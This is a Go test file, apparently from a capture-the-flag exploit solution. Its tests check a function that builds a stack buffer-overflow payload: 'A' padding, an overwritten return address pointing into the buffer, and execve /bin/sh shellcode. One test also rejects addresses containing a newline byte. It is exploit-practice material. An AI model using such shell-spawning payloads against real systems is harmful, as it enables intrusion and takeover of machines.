package solve

import (
	"bytes"
	"encoding/binary"
	"testing"
)

func TestShellcodePayloadPlacesCodeAfterReturnSlot(t *testing.T) {
	const buf = uint64(0x7fffffffe000)
	const off = 24
	payload, ok := shellcodePayload(buf, off)
	if !ok {
		t.Fatal("shellcodePayload rejected a valid payload")
	}
	if got, want := len(payload), off+8+len(execveBinSh); got != want {
		t.Fatalf("payload length = %d, want %d", got, want)
	}
	if !bytes.Equal(payload[:off], bytes.Repeat([]byte{'A'}, off)) {
		t.Fatalf("padding = %q, want %d 'A' bytes", payload[:off], off)
	}
	if got := binary.LittleEndian.Uint64(payload[off : off+8]); got != buf+off+8 {
		t.Fatalf("return slot = %#x, want %#x", got, buf+off+8)
	}
	if !bytes.Equal(payload[off+8:], execveBinSh) {
		t.Fatalf("shellcode = %x, want %x", payload[off+8:], execveBinSh)
	}
}

func TestShellcodePayloadRejectsNewline(t *testing.T) {
	// buf+off+8 == 0x...0a puts a newline in the return address.
	payload, ok := shellcodePayload(0x7fffffffe0ea, 24)
	if ok || payload != nil {
		t.Fatalf("shellcodePayload accepted a payload containing a newline: %x", payload)
	}
}
